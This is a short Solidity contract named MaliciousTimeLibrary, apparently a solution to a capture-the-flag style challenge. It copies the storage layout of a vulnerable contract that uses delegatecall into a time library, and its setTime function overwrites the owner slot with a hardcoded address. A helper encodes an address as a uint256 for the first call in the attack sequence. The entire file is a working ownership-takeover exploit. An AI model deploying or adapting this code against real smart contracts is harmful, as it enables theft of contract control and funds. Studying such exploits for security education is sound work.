// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

contract MaliciousTimeLibrary {
    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;

    function setTime(uint256) public {
        owner = 0x551C7733E5ff92F5fFFb7d2f78D306176774D218;
    }

    function getParameterForFirstCall(address contractAddress) public pure returns(uint256) {
        return uint256(uint160(contractAddress));
    }
}